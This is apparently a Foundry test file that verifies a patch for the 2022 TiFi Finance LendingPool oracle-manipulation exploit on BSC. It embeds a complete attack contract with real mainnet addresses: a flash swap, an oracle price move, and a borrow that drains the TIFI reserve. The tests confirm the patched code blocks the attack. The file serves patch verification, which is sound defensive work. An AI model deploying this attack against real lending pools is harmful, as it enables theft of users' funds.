// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the TiFi Finance LendingPool exploit (BSC, December 2022).
//
// The fix (patch/fix.diff): LendingPool.getPriceWBNB() now recomputes the token/WBNB TiFi DEX
// pair that the GetPrice oracle reads (TiFiLibrary.pairFor over GetPrice.factory()) and reverts
// with "TIFI: PRICE_MOVED_THIS_BLOCK" if that pair's reserves were updated in the current block,
// before taking GetPrice.getTokenToBNBPrice(). The patched runtime in patch/runtime/<address>.hex
// is the patched source (patch/src/LendingPool.sol) compiled with the on-chain contract's exact
// compiler settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-12-TIFI_exp --match-path test/TIFI_patch.sol -vv

interface IERC20Lite {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IPairLite {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
}

interface IRouterLite {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface ITiFiLendingPool {
    function deposit(address token, uint256 amount) external;
    function borrow(address token, uint256 amount) external;
    function isAccountHealthy(address user) external view returns (bool);
    function getUserAccount(address user)
        external
        view
        returns (uint256 totalLiquidityBalanceBase, uint256 totalCollateralBalanceBase, uint256 totalBorrowBalanceBase);
}

address constant LENDING_POOL = 0x8A6F7834A9d60090668F5db33FEC353a7Fb4704B; // patched contract
address constant ROUTER = 0x10ED43C718714eb63d5aA57B78B54704E256024E; // PancakeRouter
address constant TIFI_ROUTER = 0xC8595392B8ca616A226dcE8F69D9E0c7D4C81FE4; // TiFi DEX router
address constant FLASH_PAIR = 0x58F876857a02D6762E0101bb5C46A8c1ED44Dc16; // PancakeSwap WBNB/BUSD
address constant ORACLE_PAIR = 0x76Fc4931d9d3A2054aEe2D59633E49b759277d69; // TiFi DEX WBNB/BUSD (read by GetPrice)
address constant TIFI_TOKEN = 0x17E65E6b9B166Fb8e7c59432F0db126711246BC0;
address constant WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
address constant BUSD = 0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56;

/// The DeFiHackLabs attack from test/TIFI_exp.sol (same calls, same constants), moved into its
/// own contract so it can run against both versions.
contract TifiAttacker {
    function run() external {
        IERC20Lite(WBNB).approve(TIFI_ROUTER, type(uint256).max);
        IERC20Lite(BUSD).approve(LENDING_POOL, type(uint256).max);
        IERC20Lite(TIFI_TOKEN).approve(ROUTER, type(uint256).max);
        IPairLite(FLASH_PAIR).swap(5 * 1e18, 500 * 1e18, address(this), new bytes(1));
    }

    function pancakeCall(address, uint256, uint256, bytes calldata) external {
        ITiFiLendingPool(LENDING_POOL).deposit(BUSD, IERC20Lite(BUSD).balanceOf(address(this)));
        _wbnbToBusd(); // move the WBNB/BUSD reserves GetPrice reads
        ITiFiLendingPool(LENDING_POOL).borrow(TIFI_TOKEN, IERC20Lite(TIFI_TOKEN).balanceOf(LENDING_POOL));
        _tifiToWbnb();
        IERC20Lite(WBNB).transfer(FLASH_PAIR, 7 * 1e18);
    }

    function _wbnbToBusd() internal {
        address[] memory path = new address[](2);
        path[0] = WBNB;
        path[1] = BUSD;
        IRouterLite(TIFI_ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            IERC20Lite(WBNB).balanceOf(address(this)), 0, path, address(this), block.timestamp
        );
    }

    function _tifiToWbnb() internal {
        address[] memory path = new address[](2);
        path[0] = TIFI_TOKEN;
        path[1] = WBNB;
        IRouterLite(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            IERC20Lite(TIFI_TOKEN).balanceOf(address(this)), 0, path, address(this), block.timestamp
        );
    }
}

contract TIFIPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x8a6f7834a9d60090668f5db33fec353a7fb4704b.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 23_778_726);
    }

    function _applyPatch() internal {
        vm.etch(LENDING_POOL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original code the attack drains the TIFI pool and nets ~87.14 WBNB.
    function test_vulnerable_poolDrained() public {
        uint256 poolTifiBefore = IERC20Lite(TIFI_TOKEN).balanceOf(LENDING_POOL);
        TifiAttacker attacker = new TifiAttacker();
        attacker.run();

        uint256 profit = IERC20Lite(WBNB).balanceOf(address(attacker));
        emit log_named_decimal_uint("pool TIFI before", poolTifiBefore, 18);
        emit log_named_decimal_uint("pool TIFI after", IERC20Lite(TIFI_TOKEN).balanceOf(LENDING_POOL), 18);
        emit log_named_decimal_uint("attacker WBNB profit", profit, 18);
        assertEq(IERC20Lite(TIFI_TOKEN).balanceOf(LENDING_POOL), 0, "TIFI pool emptied");
        assertGt(profit, 87 ether, "attacker nets > 87 WBNB");
    }

    /// Same attack against the patched LendingPool: the borrow's health check refuses the BUSD
    /// price because the WBNB/BUSD pair moved in this block; the whole transaction reverts.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolTifiBefore = IERC20Lite(TIFI_TOKEN).balanceOf(LENDING_POOL);
        uint256 poolBusdBefore = IERC20Lite(BUSD).balanceOf(LENDING_POOL);
        (uint112 r0, uint112 r1,) = IPairLite(ORACLE_PAIR).getReserves();

        TifiAttacker attacker = new TifiAttacker();
        vm.expectRevert(bytes("TIFI: PRICE_MOVED_THIS_BLOCK"));
        attacker.run();

        (uint112 r0After, uint112 r1After,) = IPairLite(ORACLE_PAIR).getReserves();
        emit log_named_decimal_uint("pool TIFI after", IERC20Lite(TIFI_TOKEN).balanceOf(LENDING_POOL), 18);
        emit log_named_decimal_uint("attacker WBNB", IERC20Lite(WBNB).balanceOf(address(attacker)), 18);
        assertEq(IERC20Lite(TIFI_TOKEN).balanceOf(LENDING_POOL), poolTifiBefore, "TIFI pool untouched");
        assertEq(IERC20Lite(BUSD).balanceOf(LENDING_POOL), poolBusdBefore, "BUSD pool untouched");
        assertEq(IERC20Lite(WBNB).balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(r0After, r0, "oracle pair WBNB reserve restored");
        assertEq(r1After, r1, "oracle pair BUSD reserve restored");
    }

    /// Honest user on the patched pool: deposit 500 BUSD and borrow TIFI within the honest
    /// collateral value; borrowing the whole TIFI reserve is still refused as unhealthy.
    function test_patched_honestBorrowStillWorks() public {
        _applyPatch();
        address user = makeAddr("honestUser");
        deal(BUSD, user, 500 ether);
        uint256 poolTifi = IERC20Lite(TIFI_TOKEN).balanceOf(LENDING_POOL);

        vm.startPrank(user);
        IERC20Lite(BUSD).approve(LENDING_POOL, type(uint256).max);
        ITiFiLendingPool(LENDING_POOL).deposit(BUSD, 500 ether);

        (, uint256 collateralBase,) = ITiFiLendingPool(LENDING_POOL).getUserAccount(user);
        emit log_named_decimal_uint("honest collateral value (BNB)", collateralBase, 18);

        // The full reserve is worth far more than ~1.46 BNB of honest collateral.
        vm.expectRevert(bytes("TIFI: ACCOUNT_UNHEALTHY"));
        ITiFiLendingPool(LENDING_POOL).borrow(TIFI_TOKEN, poolTifi);

        // A small loan (0.1% of the reserve) is within the honest collateral value.
        uint256 amount = poolTifi / 1000;
        ITiFiLendingPool(LENDING_POOL).borrow(TIFI_TOKEN, amount);
        vm.stopPrank();

        (,, uint256 borrowBase) = ITiFiLendingPool(LENDING_POOL).getUserAccount(user);
        emit log_named_decimal_uint("borrowed TIFI received", IERC20Lite(TIFI_TOKEN).balanceOf(user), 18);
        emit log_named_decimal_uint("borrow value (BNB)", borrowBase, 18);
        assertGt(IERC20Lite(TIFI_TOKEN).balanceOf(user), 0, "user received TIFI");
        assertEq(IERC20Lite(TIFI_TOKEN).balanceOf(LENDING_POOL), poolTifi - amount, "pool paid out the loan");
        assertTrue(ITiFiLendingPool(LENDING_POOL).isAccountHealthy(user), "account healthy");
    }

    /// The guard only rejects a pair that moved in the current block: in the next block the
    /// same pair prices again, so an honest borrow after an ordinary swap still goes through.
    function test_patched_priceUsableInNextBlock() public {
        _applyPatch();
        address user = makeAddr("honestUser");
        deal(BUSD, user, 500 ether);
        deal(WBNB, address(this), 0.01 ether);

        vm.startPrank(user);
        IERC20Lite(BUSD).approve(LENDING_POOL, type(uint256).max);
        ITiFiLendingPool(LENDING_POOL).deposit(BUSD, 500 ether);
        vm.stopPrank();

        // An ordinary small swap on the WBNB/BUSD pair GetPrice reads.
        IERC20Lite(WBNB).approve(TIFI_ROUTER, type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = WBNB;
        path[1] = BUSD;
        IRouterLite(TIFI_ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            0.01 ether, 0, path, address(this), block.timestamp
        );

        uint256 amount = IERC20Lite(TIFI_TOKEN).balanceOf(LENDING_POOL) / 1000;
        vm.prank(user);
        vm.expectRevert(bytes("TIFI: PRICE_MOVED_THIS_BLOCK"));
        ITiFiLendingPool(LENDING_POOL).borrow(TIFI_TOKEN, amount);

        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 3);
        vm.prank(user);
        ITiFiLendingPool(LENDING_POOL).borrow(TIFI_TOKEN, amount);
        assertGt(IERC20Lite(TIFI_TOKEN).balanceOf(user), 0, "borrow goes through in the next block");
    }
}
